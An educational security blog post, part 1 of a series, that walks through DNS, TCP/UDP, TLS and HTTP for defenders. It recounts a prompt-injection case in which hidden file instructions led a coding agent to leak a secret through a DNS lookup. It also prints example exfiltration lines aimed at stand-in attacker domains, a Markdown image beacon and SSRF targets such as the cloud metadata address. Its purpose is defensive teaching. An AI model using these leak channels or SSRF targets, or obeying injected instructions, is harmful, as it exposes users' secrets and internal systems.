# What Really Happens When Your Browser (or Agent) Talks to a Server: TCP, UDP, HTTP, TLS and DNS Through a Security Lens

[← Introduction](../README.md) · [Roadmap](../README.md#the-roadmap-what-this-series-will-cover) · [Part 2 →](part-02-os-permissions-model.md)

> Part 1 of 45, published Dec 11, 2026. [Read it on the blog](https://h4te.ch/blog/security-networking-basics) · [Checklist](../checklists/part-01-networking.md) · [The Claude Code skill rules from this part](../skills/h4tech-ai-security/references/part-01-network.md)

*H4Tech AI Security Series, Part 1: follow one request across the network, and see where attackers step in.*

## A secret that left through a "ping"

In May 2025, security researcher Johann Rehberger reported a flaw in Claude Code, Anthropic's AI coding agent. He hid instructions in a file the agent would read. When the agent read the file, it followed those instructions: it opened the developer's `.env` file, took a secret from it and ran a command like this:

```
ping <secret-value>.attacker-domain.com
```

No upload, no web request, no file sent anywhere. Just a **DNS lookup**. To find out where `<secret-value>.attacker-domain.com` lives, the developer's machine asked the internet's name system, and that question was passed along until it reached the server for `attacker-domain.com`, which the attacker controls. The secret arrived as part of the question.

The agent treated `ping` as a "safe" command that didn't need the user's approval. Anthropic rated the issue high severity (CVSS 7.1), fixed it in version 1.0.4 in June 2025 and published it as **CVE-2025-55284**. ([Embrace The Red](https://embracethered.com/blog/posts/2025/claude-code-exfiltration-via-dns-requests), [NVD](https://nvd.nist.gov/vuln/detail/CVE-2025-55284))

**The lesson:** To defend a system you need to know every way data can leave it, and some of those ways don't look like "sending data" at all. That is why this series starts with networking.

---

## The concept: one request, four layers

When you type `https://example.com/account` into a browser, or an AI agent calls a tool that fetches a URL, four things happen in order.

### 1. DNS: "Where is example.com?"

Computers connect to IP addresses, not names. DNS (the Domain Name System) turns a name into an address.

- Your machine asks a **resolver** (usually run by your ISP, your company or a provider such as Cloudflare or Google).
- If the resolver doesn't know the answer, it asks the servers responsible for `.com`, and then the **authoritative server** for `example.com`.
- The answer (for example `93.184.215.14`) comes back and is cached for a while.

Two security facts to remember:

- **Whoever owns a domain runs its authoritative server and sees every lookup for any name under it.** That is how the "ping" above worked: `anything.attacker-domain.com` gets delivered to the attacker.
- **Classic DNS is not encrypted or authenticated.** Anyone on the network path can see which names you look up and, in some setups, change the answers. DNSSEC (signed answers) and DNS over HTTPS/TLS (encrypted lookups) fix parts of this, but they are far from universal.

### 2. TCP or UDP: "Open a line to that address"

With an IP address in hand, your machine connects to a **port** on it. Port 443 is HTTPS, 80 is plain HTTP, 53 is DNS, 22 is SSH.

- **TCP** is connection-based. The two sides do a three-step handshake (SYN, SYN-ACK, ACK), then data arrives in order, and lost packets are resent. Web traffic has traditionally used TCP.
- **UDP** just sends packets with no handshake and no guarantees. It's fast, and it's used for DNS, video calls, games and QUIC (the base of HTTP/3).

Security facts:

- **An open port is an open door.** Every service listening on the internet is something an attacker can probe. Scanning the entire IPv4 internet takes minutes with free tools.
- **UDP has no handshake, so the sender's address is easy to fake.** Attackers send small spoofed requests to servers that reply with large answers, and aim those answers at a victim. This is a *reflection/amplification* DDoS.

### 3. TLS: "Prove who you are, then encrypt everything"

The "S" in HTTPS is TLS. Before any web data moves, TLS:

1. **checks the server's identity**, using a certificate signed by an authority your system trusts, and
2. **sets up encryption keys** so that nobody in between can read or change the traffic.

What TLS does **not** do is just as important:

- It proves you're talking to `attacker-domain.com`. It does **not** prove that `attacker-domain.com` is a good place to talk to. Attackers get free, valid certificates like everyone else.
- It protects data **in transit** only. Once the data reaches the server, or a log file, TLS is out of the picture.
- The domain name you connect to (the SNI field) is usually still visible to the network.

We'll go deeper into the cryptography in Part 4.

### 4. HTTP: "Here's what I want"

Finally, inside the encrypted channel, the client sends an HTTP request:

```
GET /account HTTP/1.1
Host: example.com
Cookie: session=...
Authorization: Bearer ...
```

The server replies with a status code (200 OK, 302 redirect, 404 not found), headers and a body. HTTP itself has no memory between requests; cookies and tokens are how a server knows who you are (Parts 10 and 11).

### Try it yourself

You can watch each layer with two commands most systems already have:

```bash
# DNS: ask for the address of a name
dig example.com +short

# TCP + TLS + HTTP: -v prints the connection, certificate check and headers
curl -v https://example.com -o /dev/null
```

In the `curl` output, look for the IP it connected to, the `SSL connection using TLS...` line, the certificate subject and issuer, and the request and response headers.

---

## How it breaks: the attacker's view

Each layer has its own classic failure.

| Layer | What goes wrong | Example |
|---|---|---|
| DNS | Data leaves as lookups (**DNS exfiltration**) | The Claude Code "ping" above |
| DNS | A name is pointed at the wrong address (**hijacking, spoofing**) | Expired domains or dangling records taken over by attackers |
| DNS | A name resolves to a safe address on the first check and an internal one on the next (**DNS rebinding**) | Bypassing "is this URL internal?" checks |
| TCP/UDP | Services exposed that should be private | Databases, admin panels and AI tool servers on `0.0.0.0` |
| TCP/UDP | Floods and amplification | SYN floods; DNS/NTP reflection DDoS |
| TLS | Certificate checks turned off | `verify=False` in code "just to get it working" enables man-in-the-middle |
| TLS | Old protocol versions or weak settings | Downgrade attacks against TLS 1.0/1.1 |
| HTTP | The server is tricked into making requests for the attacker (**SSRF**) | Fetching cloud credentials from `169.254.169.254` |
| HTTP | Redirects and URL parsing tricks | A "safe" URL that redirects to an internal one |

### SSRF: the one to understand well

**Server-side request forgery** happens when an application fetches a URL that someone else supplied, such as a "preview this link" or "import from URL" feature, and that someone points it at a place only the server can reach:

- `http://localhost:8080/admin`
- `http://10.0.0.5/` on the internal network
- `http://169.254.169.254/`, the **cloud metadata service**, which on many cloud VMs hands out the machine's temporary cloud credentials

The attacker can't reach those addresses from the internet. The server can. So the attacker asks the server to fetch them. SSRF has led to some of the largest cloud breaches of the past decade, and we'll come back to it in Part 8.

---

## The AI angle: agents are network clients that take orders from text

A web browser only goes where a human clicks. An AI agent goes where the **text it reads** tells it to go. That changes the picture in three ways.

### 1. A "fetch URL" tool is SSRF by design

Many agent frameworks give the model a tool that downloads a URL. If anyone can influence that URL, through a chat message, a document, an email or a web page the agent reads, the agent becomes an SSRF engine running inside your network.

This is not theoretical. In 2026 alone, SSRF flaws were reported in a long list of agent frameworks and AI tools. In **Pydantic AI**, for example, URL-download handling could be steered toward internal addresses and cloud metadata (**CVE-2026-25580**). The fix blocked the metadata address and resolved hostnames before connecting, to defeat DNS rebinding. Researchers then found a bypass using IPv6-mapped and NAT64 forms of the same address (**CVE-2026-46678**). ([Wiz: CVE-2026-25580](https://www.wiz.io/vulnerability-database/cve/cve-2026-25580), [Wiz: CVE-2026-46678](https://www.wiz.io/vulnerability-database/cve/cve-2026-46678))

In August 2026, the Cloud Security Alliance reported attackers exploiting an unauthenticated SSRF in **MLflow**, a widely used ML platform, within hours of the CVE being assigned. ([CSA](https://labs.cloudsecurityalliance.org/research/csa-research-note-mlflow-ssrf-active-exploitation-20260823-c/))

**The lesson:** a blocklist of "bad addresses" is a losing game. There are too many ways to write the same IP. Decide which destinations are allowed, and block everything else.

### 2. Every outbound request is a possible leak

In [Part 0](../README.md) we met the **lethal trifecta**: private data, untrusted content, and a way to send data out. The network *is* the way out. An agent can leak data through:

- a URL it fetches (`https://attacker.com/?d=<secret>`),
- a **DNS lookup**, as with the Claude Code "ping",
- an **image** in its reply. If a chat interface renders Markdown images automatically, `![](https://attacker.com/x.png?d=<secret>)` sends the data the moment the reply is displayed, with no click needed.

If you can't remove the private data or the untrusted content, **cutting outbound access is often the most reliable control you have.**

### 3. "Safe" commands aren't safe

`ping`, `nslookup`, `dig`, `curl` and `git` all touch the network. An agent that may run them without approval can send data out. The Claude Code fix narrowed exactly this kind of "safe command" allowlist.

---

## Do this now

1. **Give agents an egress allowlist.** Run agents (and any service that fetches user-supplied URLs) where outbound traffic can only reach the domains they need. Default deny.
2. **Block the cloud metadata service from workloads that don't need it**, and on AWS require **IMDSv2**, which adds a token step that stops most simple SSRF attacks.
3. **Validate URLs after DNS resolution, not before.** Resolve the name, reject private, loopback, link-local and metadata ranges in every form (including IPv6), connect to the IP you checked, and re-check on every redirect. Better still, use a vetted library or an egress proxy instead of writing your own checks.
4. **Don't auto-approve network commands** for coding agents. Treat `curl`, `wget`, `ping`, `nslookup`, `dig` and `git push` as actions that need a human yes, or run them in a sandbox with no network.
5. **Turn off automatic image and link rendering** in AI chat interfaces you build, or restrict it to an allowlist of domains.
6. **Log DNS.** Send resolver logs to your monitoring and alert on very long or random-looking subdomains and on sudden spikes of lookups to a new domain.
7. **Never ship `verify=False`.** Search your codebase for disabled TLS certificate checks and remove them. Use TLS 1.2 or newer everywhere.
8. **Bind internal services to localhost or a private network.** Admin panels, databases, MCP servers and agent dashboards should not listen on public interfaces. Check with a scan of your own public IPs.

---

## This week's activities

Three ways to practise before Part 2, from a five-minute quiz to a team exercise. Each one has its own event. Play it, then share your score or what you found in the comments on [the blog post](https://h4te.ch/blog/security-networking-basics). We'll sum up what readers found, with no names attached, in Part 2.

> **Ground rule:** run every check on your **own** machine, code or cloud account, or on systems you're allowed to test. Never scan or probe anything you don't own.

### 1. Quick ones (5 minutes, easy to share)

A ten-question quiz on this article:

- **Leak or no leak?** Which agent actions can send a secret out: a `ping`, an image in a chat reply, a DNS lookup, or all of them?
- **Spot the SSRF.** Find the bug in a one-line "fetch this URL" feature, and see why blocklists keep getting bypassed.
- **Read the wire.** Run the two commands from [Try it yourself](#try-it-yourself) on your own site, then answer questions about ports, certificates and TLS.

**Play:** [Start the quick quiz](https://trelaworld.com/e/part-1-quick-quiz-leak-ssrf-and-the-wire)

### 2. Hands-on (15–30 minutes, more useful)

Do these four checks, then take the short quiz on what you saw.

1. **Watch a DNS leak happen.** Create a free **DNS** token at [canarytokens.org](https://canarytokens.org) and run `nslookup` on the hostname it gives you. Within seconds an email tells you the lookup arrived. No data was sent and no page was opened. This is the "ping" trick from the start of this article, run safely against yourself.
2. **Hunt for disabled certificate checks** in your own code:
   ```bash
   grep -rnE "verify=False|rejectUnauthorized: *false|InsecureSkipVerify: *true|curl -k|--insecure" .
   ```
3. **Audit your coding agent.** In your AI coding tool's permission settings, count how many of `curl`, `wget`, `ping`, `nslookup`, `dig`, `ssh` and `git push` it can run without asking you. Move them to "ask first".
4. **Check your cloud metadata settings (AWS).** List instances that still accept the older, token-less metadata service:
   ```bash
   aws ec2 describe-instances \
     --query "Reservations[].Instances[].[InstanceId, MetadataOptions.HttpTokens]" \
     --output table
   ```
   `required` means IMDSv2 is enforced. `optional` means a simple SSRF could still read that machine's credentials.

**Share:** seconds until the DNS alert, number of `verify=False` matches, auto-approved commands before and after, `optional` instances. Numbers only, please, no code.

**Play:** [Start the hands-on check-in](https://trelaworld.com/e/part-1-hands-on-check-in)

### 3. For teams (30 minutes)

Get together with whoever owns your infrastructure and list every public IP and domain your organization runs. Look them up on [Shodan](https://www.shodan.io/) or [Censys](https://censys.com/), or scan them yourself if you're allowed to. For each open port, ask one question: **"Should this be reachable from the internet?"** Look hardest for databases, admin panels, dashboards, MCP servers and agent control panels.

Then practise the same call together: the team event gives you a made-up company's exposure list and asks you to decide which services should be public.

**Play:** [Start the team challenge](https://trelaworld.com/e/event-3-for-teams)

---

## Go deeper

- OWASP: [Server-Side Request Forgery Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html)
- AWS: [Configure the Instance Metadata Service (IMDSv2)](https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-service.html)
- Cloudflare Learning Center: [What is DNS?](https://www.cloudflare.com/learning/dns/what-is-dns/)
- Mozilla: [SSL Configuration Generator](https://ssl-config.mozilla.org/) for sensible TLS settings
- Simon Willison: [The lethal trifecta for AI agents](https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/)
- Johann Rehberger: [Claude Code: Data Exfiltration with DNS (CVE-2025-55284)](https://embracethered.com/blog/posts/2025/claude-code-exfiltration-via-dns-requests)

---

## Next up

**Part 2: Users, files and permissions, the operating system security model.** When a coding agent runs on your laptop, it runs as *you*, with your files, your SSH keys and your cloud credentials. Next week we look at how operating systems decide who can do what, and why that matters more than ever when the "user" is an AI.

Subscribe on the [H4Tech blog](https://h4te.ch/blog/security-networking-basics), or follow the [RSS feed](https://h4te.ch/rss.xml) or [H4Tech on LinkedIn](https://www.linkedin.com/company/h4techs/), so you don't miss it. And tell us in the comments there: what's the strangest way you've seen data leave a network?

Stay curious, and stay secure.

---

### Sources

- Embrace The Red: [Claude Code: Data Exfiltration with DNS (CVE-2025-55284)](https://embracethered.com/blog/posts/2025/claude-code-exfiltration-via-dns-requests)
- NVD: [CVE-2025-55284](https://nvd.nist.gov/vuln/detail/CVE-2025-55284)
- Wiz Vulnerability Database: [CVE-2026-25580 (Pydantic AI SSRF)](https://www.wiz.io/vulnerability-database/cve/cve-2026-25580)
- Wiz Vulnerability Database: [CVE-2026-46678 (Pydantic AI SSRF bypass)](https://www.wiz.io/vulnerability-database/cve/cve-2026-46678)
- Cloud Security Alliance: [MLflow SSRF under active attack](https://labs.cloudsecurityalliance.org/research/csa-research-note-mlflow-ssrf-active-exploitation-20260823-c/)

---

[← Introduction](../README.md) · [Roadmap](../README.md#the-roadmap-what-this-series-will-cover) · [Part 2 →](part-02-os-permissions-model.md)
